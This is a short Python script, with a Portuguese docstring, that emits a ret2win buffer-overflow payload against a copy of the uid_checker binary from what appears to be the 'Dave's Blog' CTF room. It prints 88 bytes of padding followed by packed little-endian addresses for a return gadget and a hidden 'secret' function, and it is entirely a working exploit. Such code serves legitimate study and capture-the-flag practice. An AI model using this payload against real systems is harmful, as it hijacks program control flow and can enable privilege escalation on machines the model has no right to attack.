#!/usr/bin/env python3
"""Emite o payload ret2win da cópia de uid_checker da sala Dave's Blog."""

import argparse
import struct
import sys


def number(value: str) -> int:
    return int(value, 0)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--offset", type=int, default=88)
    parser.add_argument("--ret", type=number, default=0x40079D)
    parser.add_argument("--secret", type=number, default=0x4006A7)
    args = parser.parse_args()
    sys.stdout.buffer.write(b"A" * args.offset)
    sys.stdout.buffer.write(struct.pack("<QQ", args.ret, args.secret))
    sys.stdout.buffer.write(b"\n")


if __name__ == "__main__":
    main()
